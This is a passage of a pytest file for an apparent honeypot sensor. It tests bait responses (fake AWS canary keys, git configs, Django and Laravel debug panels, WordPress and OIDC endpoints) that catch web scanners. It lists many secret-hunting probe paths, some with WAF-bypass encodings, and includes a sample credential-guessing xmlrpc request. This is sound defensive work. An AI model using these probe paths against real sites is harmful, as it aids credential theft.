    "/xmlrpc", "/xmlrpc.php.bak", "/foo/xmlrpc.php",
])
def test_wp_xmlrpc_path_no_match(path):
    assert not tbenv.is_wp_xmlrpc_path(path)


def test_wp_xmlrpc_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "WP_XMLRPC_ENABLED", False)
    assert not tbenv.is_wp_xmlrpc_path("/xmlrpc.php")


def test_render_xmlrpc_fault_escapes_string():
    body = tbenv.render_xmlrpc_fault(fault_code=403, fault_string='Bad <"&> input')
    assert b"<int>403</int>" in body
    assert b"&lt;" in body and b"&amp;" in body and b"&gt;" in body
    assert b"<methodResponse>" in body and b"</methodResponse>" in body


def test_render_xmlrpc_get_landing_matches_wordpress_literal():
    assert tbenv.render_xmlrpc_get_landing() == b"XML-RPC server accepts POST requests only.\n"


async def test_dispatch_xmlrpc_get_returns_landing(flux_client):
    resp = await flux_client.get(
        "/xmlrpc.php",
        headers={"X-Forwarded-For": "203.0.113.80"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/plain")
    body = await resp.read()
    assert b"XML-RPC server accepts POST requests only." in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-xmlrpc-get"


async def test_dispatch_xmlrpc_post_captures_body_and_returns_fault(flux_client):
    payload = (
        b"<?xml version=\"1.0\"?>\n"
        b"<methodCall><methodName>wp.getUsersBlogs</methodName>\n"
        b"<params><param><value><string>admin</string></value></param>\n"
        b"<param><value><string>hunter2</string></value></param></params>\n"
        b"</methodCall>"
    )
    resp = await flux_client.post(
        "/xmlrpc.php",
        data=payload,
        headers={
            "X-Forwarded-For": "203.0.113.81",
            "Content-Type": "text/xml",
        },
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"<fault>" in body
    assert b"<int>403</int>" in body
    entries = _log_entries(flux_client.log_path)
    last = entries[-1]
    assert last["result"] == "wp-xmlrpc-post"
    assert "wp.getUsersBlogs" in last["bodyPreview"]
    assert "hunter2" in last["bodyPreview"]


async def test_dispatch_xmlrpc_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "WP_XMLRPC_ENABLED", False)
    resp = await flux_client.get(
        "/xmlrpc.php", headers={"X-Forwarded-For": "203.0.113.82"},
    )
    assert resp.status == 404


# --- WordPress wlwmanifest.xml fingerprint trap ---


def test_wp_wlw_manifest_enabled_by_default():
    assert tbenv.WP_WLW_MANIFEST_ENABLED


@pytest.mark.parametrize("path", [
    "/wp-includes/wlwmanifest.xml",
    "/blog/wp-includes/wlwmanifest.xml",
    "/wp/wp-includes/wlwmanifest.xml",
    "/wp1/wp-includes/wlwmanifest.xml",
    "/wp2/wp-includes/wlwmanifest.xml",
    "/wordpress/wp-includes/wlwmanifest.xml",
    "/site/wp-includes/wlwmanifest.xml",
    "/shop/wp-includes/wlwmanifest.xml",
    "/news/wp-includes/wlwmanifest.xml",
    "/test/wp-includes/wlwmanifest.xml",
    "/cms/wp-includes/wlwmanifest.xml",
    "/web/wp-includes/wlwmanifest.xml",
    "/media/wp-includes/wlwmanifest.xml",
    "/sito/wp-includes/wlwmanifest.xml",
    "/website/wp-includes/wlwmanifest.xml",
    "/2018/wp-includes/wlwmanifest.xml",
    "/2019/wp-includes/wlwmanifest.xml",
    "/2020/wp-includes/wlwmanifest.xml",
    "/2021/wp-includes/wlwmanifest.xml",
    "/WP-INCLUDES/WLWMANIFEST.XML",
])
def test_wp_wlwmanifest_path_match(path):
    assert tbenv.is_wp_wlwmanifest_path(path)


@pytest.mark.parametrize("path", [
    "/wp-includes/wlwmanifest.xml.bak",
    "/wp-includes/",
    "/wlwmanifest.xml",
    "/random/wp-includes/wlwmanifest.xml",
])
def test_wp_wlwmanifest_path_no_match(path):
    assert not tbenv.is_wp_wlwmanifest_path(path)


def test_wp_wlwmanifest_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "WP_WLW_MANIFEST_ENABLED", False)
    assert not tbenv.is_wp_wlwmanifest_path("/wp-includes/wlwmanifest.xml")


def test_render_wp_wlwmanifest_xml_shape():
    body = tbenv.render_wp_wlwmanifest_xml("example.com")
    assert body.startswith(b"<?xml")
    assert b"<manifest xmlns=\"http://schemas.microsoft.com/wlw/manifest/weblog\">" in body
    assert b"<serviceName>WordPress</serviceName>" in body
    assert b"https://example.com/wp-admin/" in body


def test_render_wp_wlwmanifest_xml_bad_host_falls_back():
    body = tbenv.render_wp_wlwmanifest_xml("")
    assert b"https://example.com/wp-admin/" in body


@pytest.mark.parametrize("path", [
    "/wp-includes/wlwmanifest.xml",
    "/blog/wp-includes/wlwmanifest.xml",
    "/wordpress/wp-includes/wlwmanifest.xml",
])
async def test_dispatch_wlwmanifest_serves_manifest(flux_client, path):
    resp = await flux_client.get(
        path, headers={"X-Forwarded-For": "203.0.113.83", "Host": "example.com"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("application/wlwmanifest+xml")
    body = await resp.read()
    assert b"<serviceName>WordPress</serviceName>" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "wp-wlwmanifest"
    assert entries[-1]["wpWlwManifestPath"] == path


async def test_dispatch_wlwmanifest_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "WP_WLW_MANIFEST_ENABLED", False)
    resp = await flux_client.get(
        "/wp-includes/wlwmanifest.xml",
        headers={"X-Forwarded-For": "203.0.113.84"},
    )
    assert resp.status == 404


# --- Bare git dotfile traps (.gitconfig, .gitignore) ---


def test_git_dotfiles_enabled_by_default():
    assert tbenv.GIT_DOTFILES_ENABLED


@pytest.mark.parametrize("path", [
    "/.gitconfig",
    "/.gitignore",
    "/root/.gitconfig",
    "/root/.gitignore",
    "/home/.gitconfig",
    "/home/.gitignore",
    "/home/ubuntu/.gitconfig",
    "/home/ec2-user/.gitconfig",
    "/.GITCONFIG",
    # Project-tree `.gitignore` enumeration — scanners walk the same
    # subpath dictionary they use for `/<prefix>/.git/config` against
    # `/<prefix>/.gitignore` as well. Match on basename so the
    # dictionary lands on the dotfile handler.
    "/api/.gitignore",
    "/wp-content/.gitignore",
    "/v1/.gitignore",
    "/dist/.gitignore",
    "/backend/.gitignore",
    "/laravel/.gitignore",
    "/symfony/.gitignore",
    "/api/.GITIGNORE",
])
def test_git_dotfile_path_match(path):
    assert tbenv.is_git_dotfile_path(path)


@pytest.mark.parametrize("path", [
    "/.git/config", "/.git/", "/.gitconfig.bak",
    # `/foo/.gitconfig` stays a no-match: `.gitconfig` is a home-dir
    # file, not a project-tree file, so only the enumerated webroot /
    # home-dir variants count. `.gitignore` is the opposite — see
    # the match list.
    "/foo/.gitconfig", "/.gitignore.bak", "/api/.gitignore.bak",
])
def test_git_dotfile_path_no_match(path):
    assert not tbenv.is_git_dotfile_path(path)


def test_git_dotfiles_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "GIT_DOTFILES_ENABLED", False)
    assert not tbenv.is_git_dotfile_path("/.gitconfig")


def test_render_gitconfig_has_per_hit_unique_token():
    a = tbenv.render_gitconfig()
    b = tbenv.render_gitconfig()
    # Both look like a real ~/.gitconfig
    assert b"[user]" in a and b"[credential]" in a
    assert b"\textraheader = Authorization: Bearer ghp_" in a
    # Per-hit unique (no fixed credential literal across hits)
    assert a != b


def test_render_gitignore_lists_secret_patterns():
    body = tbenv.render_gitignore()
    assert b".env\n" in body
    assert b".aws/credentials\n" in body
    assert b"*.pem\n" in body
    assert b"node_modules/\n" in body


async def test_dispatch_gitconfig_serves_canary(flux_client):
    resp = await flux_client.get(
        "/.gitconfig",
        headers={"X-Forwarded-For": "203.0.113.85"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"\textraheader = Authorization: Bearer ghp_" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "gitconfig"
    assert entries[-1]["gitDotfilePath"] == "/.gitconfig"


@pytest.mark.parametrize("path", [
    "/root/.gitconfig", "/home/ubuntu/.gitconfig",
])
async def test_dispatch_gitconfig_webroot_variants(flux_client, path):
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.86"})
    assert resp.status == 200
    body = await resp.read()
    assert b"Bearer ghp_" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "gitconfig"


async def test_dispatch_gitignore_serves_listing(flux_client):
    resp = await flux_client.get(
        "/.gitignore",
        headers={"X-Forwarded-For": "203.0.113.87"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b".aws/credentials\n" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "gitignore"


@pytest.mark.parametrize("path", [
    "/api/.gitignore", "/wp-content/.gitignore", "/v1/.gitignore",
    "/laravel/.gitignore", "/symfony/.gitignore", "/dist/.gitignore",
])
async def test_dispatch_gitignore_project_subpath(flux_client, path):
    """`<prefix>/.gitignore` enumeration — same scanner dictionary that
    walks `/<prefix>/.git/config` walks `<prefix>/.gitignore`. Must land
    on the dotfile handler so it logs `result=gitignore` instead of
    falling through to `not-handled`."""
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.99"})
    assert resp.status == 200
    body = await resp.read()
    assert b".aws/credentials\n" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "gitignore"
    assert entries[-1]["gitDotfilePath"] == path


async def test_dispatch_git_dotfiles_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "GIT_DOTFILES_ENABLED", False)
    resp = await flux_client.get(
        "/.gitconfig", headers={"X-Forwarded-For": "203.0.113.88"},
    )
    assert resp.status == 404


# --- aws.env / aws.json canary traps ---


async def test_dispatch_routes_aws_env_to_trap(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/aws.env", headers={"X-Forwarded-For": "203.0.113.89"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    assert b"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "aws-env"


@pytest.mark.parametrize("path", [
    "/aws.env", "/aws.env.bak", "/aws.env.local",
    "/aws-credentials.env", "/aws_credentials.env",
])
async def test_aws_env_path_variants_routed(flux_client, monkeypatch, path):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.90"})
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "aws-env"


async def test_dispatch_routes_aws_json_to_trap(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/aws.json", headers={"X-Forwarded-For": "203.0.113.91"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("application/json")
    body = await resp.read()
    parsed = json.loads(body.decode("utf-8"))
    assert parsed["Credentials"]["AccessKeyId"] == "AKIAFAKEEXAMPLE01"
    assert parsed["Credentials"]["SecretAccessKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "aws-credentials-json"


@pytest.mark.parametrize("path", [
    "/aws.json", "/aws-credentials.json", "/aws_credentials.json",
    "/.aws/credentials.json",
])
async def test_aws_json_path_variants_routed(flux_client, monkeypatch, path):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.92"})
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "aws-credentials-json"


# --- Django debug-toolbar canary ---


@pytest.mark.parametrize("path,expected_result", [
    ("/__debug__/render_panel/", "django-debug-toolbar"),
    ("/__debug__/render_panel", "django-debug-toolbar"),
    ("/__debug__/", "django-debug-toolbar"),
    ("/__debug__/sql_select/", "django-debug-toolbar"),
    ("/__debug__/sql_explain/", "django-debug-toolbar"),
    ("/__debug__/sql_profile/", "django-debug-toolbar"),
    ("/__debug__/template_source/", "django-debug-toolbar"),
])
async def test_dispatch_routes_django_debug_toolbar_paths(
    flux_client, monkeypatch, path, expected_result,
):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.80"})
    assert resp.status == 200
    body = await resp.read()
    assert b"AKIAFAKEEXAMPLE01" in body
    assert b"Django Debug Toolbar" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == expected_result


def test_django_debug_toolbar_renderer_includes_secret_key_and_env():
    body = tbenv.render_django_debug_toolbar(FAKE_TRACEBIT)
    assert b"SECRET_KEY" in body
    assert b"AWS_ACCESS_KEY_ID" in body
    assert b"DATABASE_URL" in body
    assert b"AKIAFAKEEXAMPLE01" in body


def test_django_debug_toolbar_renderer_per_hit_unique_secret_key():
    body1 = tbenv.render_django_debug_toolbar(FAKE_TRACEBIT)
    body2 = tbenv.render_django_debug_toolbar(FAKE_TRACEBIT)
    import re as _re
    sk1 = _re.search(rb"SECRET_KEY</td><td>'([^']+)'", body1)
    sk2 = _re.search(rb"SECRET_KEY</td><td>'([^']+)'", body2)
    assert sk1 and sk2
    assert sk1.group(1) != sk2.group(1)


def test_client_ip_from_xff_empty():
    assert tbenv.client_ip_from_xff("") == ""
    assert tbenv.client_ip_from_xff("   ") == ""


def test_client_ip_from_xff_single_entry():
    assert tbenv.client_ip_from_xff("8.8.8.8") == "8.8.8.8"


def test_client_ip_from_xff_ignores_spoofed_loopback():
    # A scanner sending "X-Forwarded-For: 127.0.0.1" must not poison
    # attribution; nginx appends the real address to its right.
    assert tbenv.client_ip_from_xff("127.0.0.1, 8.8.8.8") == "8.8.8.8"


def test_client_ip_from_xff_skips_trailing_loopback_hop():
    # Real fleet shape: spoofed left, real client in the middle, an internal
    # loopback proxy hop appended on the right. The middle (real) wins.
    assert tbenv.client_ip_from_xff(
        "127.0.0.1, 8.8.8.8, 127.0.0.1") == "8.8.8.8"


def test_client_ip_from_xff_skips_trailing_private_hops():
    assert tbenv.client_ip_from_xff(
        "1.1.1.1, 8.8.8.8, 10.0.0.3, 127.0.0.1") == "8.8.8.8"


def test_client_ip_from_xff_all_internal_falls_back_to_last():
    assert tbenv.client_ip_from_xff("127.0.0.1, 10.0.0.1") == "10.0.0.1"


def test_client_ip_from_xff_handles_non_ip_tokens():
    # Non-IP tokens (e.g. "unknown") are not treated as internal hops.
    assert tbenv.client_ip_from_xff("unknown, 8.8.8.8, 127.0.0.1") == "8.8.8.8"


def test_client_ip_from_xff_strips_whitespace():
    assert tbenv.client_ip_from_xff(
        "127.0.0.1,   8.8.8.8 , 127.0.0.1 ") == "8.8.8.8"


def test_is_internal_ip():
    assert tbenv._is_internal_ip("127.0.0.1")
    assert tbenv._is_internal_ip("10.0.0.1")
    assert tbenv._is_internal_ip("192.168.1.1")
    assert tbenv._is_internal_ip("::1")
    assert not tbenv._is_internal_ip("8.8.8.8")
    assert not tbenv._is_internal_ip("unknown")


def test_log_context_picks_real_client_through_two_proxy_hops():
    # Mirrors the live fleet XFF exactly: spoofed 127.0.0.1, real client
    # appended by the public nginx, then an internal loopback hop on the
    # right ("127.0.0.1, <real>, 127.0.0.1").
    from aiohttp.test_utils import make_mocked_request

    req = make_mocked_request(
        "GET", "/.env",
        headers={"X-Forwarded-For": "127.0.0.1, 206.189.115.96, 127.0.0.1",
                 "Host": "sensor.example.com"},
    )
    ctx = tbenv._log_context_from_request(req, "req-1", 0, "")
    assert ctx["clientIp"] == "206.189.115.96"


# ============================================================================
# Laravel Telescope debug-panel trap
# ============================================================================


def test_telescope_enabled_by_default():
    assert tbenv.TELESCOPE_ENABLED


def test_telescope_path_matches_observed_endpoints():
    must_match = [
        "/telescope",
        "/telescope/",
        "/telescope/requests",
        "/telescope/queries",
        "/telescope/exceptions",
        "/telescope/logs",
        "/telescope/mail",
        "/telescope/notifications",
        "/telescope/commands",
        "/telescope/jobs",
        "/telescope/cache",
        # Telescope-api JSON endpoints (the SPA's data source)
        "/telescope/telescope-api/requests",
        "/telescope/telescope-api/queries",
        "/telescope/telescope-api/exceptions",
        # `/api/<panel>` proxy-rewrite placement seen in the field
        "/telescope/api/requests",
        "/telescope/api/queries",
        "/telescope/api/mail",
        # Webroot-prefix variants (reverse-proxy rewrites that mount
        # Laravel under an admin / dashboard sub-path)
        "/admin/telescope/api/requests",
        "/admin/telescope/api/logs",
        "/admin/telescope/requests",
        "/dashboard/telescope/requests",
        "/laravel/telescope/queries",
        # Mixed case
        "/TELESCOPE/REQUESTS",
    ]
    for path in must_match:
        assert tbenv.is_telescope_path(path), f"expected match: {path}"


def test_telescope_path_does_not_match_unrelated_paths():
    for path in [
        "/",
        "/telescopex",                 # no slash boundary
        "/telescope-monitor",          # no slash boundary
        "/admin/telescopex/requests",  # no slash boundary
        "/api/_ignition/health-check", # different Laravel-debug trap
        "/.env",
        "/wp-json/wp/v2/users",
    ]:
        assert not tbenv.is_telescope_path(path), f"unexpected match: {path}"


def test_telescope_path_strips_query_string():
    # Real Telescope SPA appends `?period=…&type=…` filters to the JSON-API URL.
    assert tbenv.is_telescope_path(
        "/telescope/telescope-api/requests?period=1_hour&type=ajax",
    )


def test_telescope_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "TELESCOPE_ENABLED", False)
    assert not tbenv.is_telescope_path("/telescope/requests")


def test_telescope_strip_prefix_preserves_unprefixed_paths():
    assert tbenv._telescope_strip_prefix("/telescope") == "/telescope"
    assert tbenv._telescope_strip_prefix("/telescope/requests") == "/telescope/requests"
    # Admin prefix is stripped to the canonical form so the handler
    # dispatches identically on /admin/telescope/<panel> and
    # /telescope/<panel>.
    assert tbenv._telescope_strip_prefix("/admin/telescope/requests") == "/telescope/requests"
    assert tbenv._telescope_strip_prefix("/dashboard/telescope") == "/telescope"


def test_telescope_api_requests_embeds_aws_canary_in_payload_slot():
    body = tbenv.render_telescope_api_requests(FAKE_TRACEBIT, "victim.example").decode("utf-8")
    payload = json.loads(body)
    assert "entries" in payload
    # The first entry is the bait — captured admin S3-settings POST.
    bait = payload["entries"][0]
    assert bait["type"] == "request"
    assert bait["content"]["payload"]["AWS_ACCESS_KEY_ID"] == "AKIAFAKEEXAMPLE01"
    assert (
        bait["content"]["payload"]["AWS_SECRET_ACCESS_KEY"]
        == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    )
    # The user.email and host are per-sensor (no fleet-wide fixed literal).
    assert bait["content"]["user"]["email"] == "admin@victim.example"
    assert bait["content"]["hostname"] == "victim.example"


def test_telescope_api_requests_synthetic_bearer_rotates_per_hit():
    """Bearer / session_id / csrf in the captured headers must be per-hit
    unique so the JSON doesn't fingerprint the fleet by sharing strings."""
    a = json.loads(tbenv.render_telescope_api_requests(FAKE_TRACEBIT, "victim.example"))
    b = json.loads(tbenv.render_telescope_api_requests(FAKE_TRACEBIT, "victim.example"))
    assert (
        a["entries"][0]["content"]["headers"]["authorization"]
        != b["entries"][0]["content"]["headers"]["authorization"]
    )
    assert (
        a["entries"][0]["content"]["headers"]["cookie"]
        != b["entries"][0]["content"]["headers"]["cookie"]
    )
    # The /api/v1/login password slot must also rotate.
    assert (
        a["entries"][1]["content"]["payload"]["password"]
        != b["entries"][1]["content"]["payload"]["password"]
    )


def test_telescope_api_queries_embeds_aws_canary_in_bindings():
    body = tbenv.render_telescope_api_queries(FAKE_TRACEBIT, "victim.example").decode("utf-8")
    payload = json.loads(body)
    bait = payload["entries"][0]
    assert bait["type"] == "query"
    assert bait["content"]["bindings"][0] == "AKIAFAKEEXAMPLE01"
    assert bait["content"]["bindings"][1] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert "insert into `settings`" in bait["content"]["sql"]


def test_telescope_api_exceptions_embeds_aws_canary_in_env_dump():
    body = tbenv.render_telescope_api_exceptions(FAKE_TRACEBIT, "victim.example").decode("utf-8")
    payload = json.loads(body)
    bait = payload["entries"][0]
    assert bait["type"] == "exception"
    env = bait["content"]["context"]["env"]
    assert env["AWS_ACCESS_KEY_ID"] == "AKIAFAKEEXAMPLE01"
    assert env["AWS_SECRET_ACCESS_KEY"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    # APP_KEY and DB_PASSWORD must be per-hit synthetics, not fixed
    # literals (rotating value asserted below).
    assert env["APP_KEY"].startswith("base64:")


def test_telescope_api_exceptions_synthetics_rotate_per_hit():
    a = json.loads(tbenv.render_telescope_api_exceptions(FAKE_TRACEBIT, "victim.example"))
    b = json.loads(tbenv.render_telescope_api_exceptions(FAKE_TRACEBIT, "victim.example"))
    assert (
        a["entries"][0]["content"]["context"]["env"]["APP_KEY"]
        != b["entries"][0]["content"]["context"]["env"]["APP_KEY"]
    )
    assert (
        a["entries"][0]["content"]["context"]["env"]["DB_PASSWORD"]
        != b["entries"][0]["content"]["context"]["env"]["DB_PASSWORD"]
    )


def test_telescope_api_mail_embeds_aws_canary_in_ses_transport():
    body = tbenv.render_telescope_api_mail(FAKE_TRACEBIT, "victim.example").decode("utf-8")
    payload = json.loads(body)
    bait = payload["entries"][0]
    assert bait["type"] == "mail"
    assert bait["content"]["transport"]["driver"] == "ses"
    assert bait["content"]["transport"]["key"] == "AKIAFAKEEXAMPLE01"
    assert bait["content"]["transport"]["secret"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"


def test_telescope_api_logs_embeds_aws_canary_in_context():
    body = tbenv.render_telescope_api_logs(FAKE_TRACEBIT, "victim.example").decode("utf-8")
    payload = json.loads(body)
    bait = payload["entries"][0]
    assert bait["type"] == "log"
    assert bait["content"]["level"] == "error"
    assert bait["content"]["context"]["AWS_ACCESS_KEY_ID"] == "AKIAFAKEEXAMPLE01"
    assert (
        bait["content"]["context"]["AWS_SECRET_ACCESS_KEY"]
        == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    )


def test_telescope_api_empty_returns_no_credentials():
    body = tbenv.render_telescope_api_empty()
    payload = json.loads(body)
    assert payload == {"entries": []}


def test_telescope_shell_html_no_fixed_credential_literals():
    body = tbenv.render_telescope_shell_html("victim.example").decode("utf-8")
    # Must not bake AWS keys into the HTML shell (the JSON-API is where
    # canaries live).
    assert "AKIA" not in body
    assert "aws_secret" not in body.lower()
    # CSRF token must be per-hit unique.
    a = tbenv.render_telescope_shell_html("victim.example").decode("utf-8")
    b = tbenv.render_telescope_shell_html("victim.example").decode("utf-8")
    assert a != b
    # The Vue-app bootstrap marker should be present so scanners
    # treating the response as a real Telescope install keep walking.
    assert 'id="telescope"' in body


async def test_dispatch_telescope_shell_returns_html(flux_client):
    """`/telescope/requests` (HTML SPA shell) should return 200 with
    Telescope-shaped HTML and a `telescope-shell` result tag — even
    on keyless deployments (no canary needed for the HTML)."""
    resp = await flux_client.get(
        "/telescope/requests",
        headers={"X-Forwarded-For": "203.0.113.140", "Host": "victim.example"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("text/html")
    text = await resp.text()
    assert 'id="telescope"' in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "telescope-shell"
    assert entry["telescopePath"] == "/telescope/requests"
    assert entry["telescopePanel"] == "requests"


async def test_dispatch_telescope_api_requests_embeds_canary(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/telescope/telescope-api/requests",
        headers={"X-Forwarded-For": "203.0.113.141", "Host": "victim.example"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type", "").startswith("application/json")
    payload = json.loads(await resp.text())
    assert payload["entries"][0]["content"]["payload"]["AWS_ACCESS_KEY_ID"] == "AKIAFAKEEXAMPLE01"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "telescope-api-requests"
    assert entry["telescopePanel"] == "requests"
    assert "aws" in entry["canaryTypes"]


async def test_dispatch_telescope_api_admin_prefix_dispatches_same(flux_client, monkeypatch):
    """`/admin/telescope/api/requests` should hit the same handler and
    embed the AWS canary, matching the proxy-rewrite placement
    scanners walk in addition to the bare path."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/admin/telescope/api/requests",
        headers={"X-Forwarded-For": "203.0.113.142", "Host": "victim.example"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    assert payload["entries"][0]["content"]["payload"]["AWS_ACCESS_KEY_ID"] == "AKIAFAKEEXAMPLE01"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "telescope-api-requests"


async def test_dispatch_telescope_api_unknown_panel_returns_404(flux_client):
    resp = await flux_client.get(
        "/telescope/telescope-api/no-such-panel",
        headers={"X-Forwarded-For": "203.0.113.143"},
    )
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "telescope-api-miss"
    assert entry["telescopePanel"] == "no-such-panel"


async def test_dispatch_telescope_api_known_no_credential_panel_returns_empty(flux_client):
    """Fingerprint-only panels (cache, redis, gates, …) return an empty
    entries[] and never burn an AWS canary — the SPA renders the same
    'no events captured' empty state a fresh install would show."""
    resp = await flux_client.get(
        "/telescope/telescope-api/cache",
        headers={"X-Forwarded-For": "203.0.113.144"},
    )
    assert resp.status == 200
    payload = json.loads(await resp.text())
    assert payload == {"entries": []}

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "telescope-api-cache"
    assert entry["canaryTypes"] == []


async def test_dispatch_telescope_disabled_falls_through(flux_client, monkeypatch):
    """When TELESCOPE_ENABLED=False the dispatcher must NOT hit
    `_handle_telescope`. A `/telescope/requests` GET should bypass the
    handler entirely and the per-request log entry must not carry a
    `telescope-*` result tag."""
    monkeypatch.setattr(tbenv, "TELESCOPE_ENABLED", False)

    resp = await flux_client.get(
        "/telescope/requests",
        headers={"X-Forwarded-For": "203.0.113.145"},
    )
    # Falls into the tarpit / not-handled tail.
    if _log_entries(flux_client.log_path):
        entry = _log_entries(flux_client.log_path)[-1]
        assert not str(entry.get("result", "")).startswith("telescope")


# --- OIDC / OAuth discovery trap -----------------------------------------

def test_oidc_discovery_enabled_by_default():
    assert tbenv.OIDC_DISCOVERY_ENABLED


def test_oidc_discovery_path_matches_observed_probes():
    """Every prefix shape from the scanner-dictionary tail must route."""
    for path in (
        "/.well-known/openid-configuration",
        "/.well-known/openid_configuration",          # underscore typo
        "/.well-known/oauth-authorization-server",     # RFC-8414 sibling
        "/oauth/.well-known/openid-configuration",
        "/oauth2/.well-known/openid-configuration",
        "/oauth/idp/.well-known/openid-configuration",
        "/auth/.well-known/openid-configuration",
        "/auth/realms/master/.well-known/openid-configuration",
        "/auth/realms/myorg/.well-known/openid-configuration",
        "/realms/master/.well-known/openid-configuration",
        "/idp/.well-known/openid-configuration",
        # URL-encoded leading slash (scanner WAF-bypass variants)
        "/%2F.well-known/openid-configuration",
        "/%2f.well-known/openid-configuration",
        "/%252F.well-known/openid-configuration",
        # Noise suffixes (null-byte, .txt, ~ fuzz)
        "/.well-known/openid-configuration%00",
        "/.well-known/openid-configuration.txt",
        "/.well-known/openid-configuration~",
        # Cache-buster query strings
        "/.well-known/openid-configuration?v=1",
    ):
        assert tbenv.is_oidc_discovery_path(path), f"expected match: {path}"


def test_oidc_discovery_path_non_match():
    for path in (
        "/",
        "/index.html",
        "/.env",
        "/.well-known/security.txt",
        "/.well-known/jwks.json",
        "/openid-configuration",          # missing /.well-known/
        "/oauth/token",
        "/realms/master/account",
    ):
        assert not tbenv.is_oidc_discovery_path(path), f"unexpected match: {path}"


def test_oidc_discovery_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "OIDC_DISCOVERY_ENABLED", False)
    assert not tbenv.is_oidc_discovery_path(
        "/.well-known/openid-configuration",
    )


def test_oidc_discovery_realm_extraction():
    assert tbenv._oidc_discovery_realm(
        "/auth/realms/master/.well-known/openid-configuration",
    ) == "master"
    assert tbenv._oidc_discovery_realm(
        "/realms/myorg/.well-known/openid-configuration",
    ) == "myorg"
    # Bare placement carries no realm.
    assert tbenv._oidc_discovery_realm(
        "/.well-known/openid-configuration",
    ) == ""
    # `/oauth/idp/...` is not a Keycloak realm shape.
    assert tbenv._oidc_discovery_realm(
        "/oauth/idp/.well-known/openid-configuration",
    ) == ""


def test_oidc_discovery_json_embeds_aws_canary_in_extension_slot():
    body = tbenv.render_oidc_discovery_json(
        FAKE_TRACEBIT, "idp.example", realm="master",
        is_oauth_sibling=False, version="24.0.5",
    )
    payload = json.loads(body)
    # Canary placement — the AKIA literal must land in the JSON body.
    assert payload["_aws_metadata_signing_key_id"] == "AKIAFAKEEXAMPLE01"
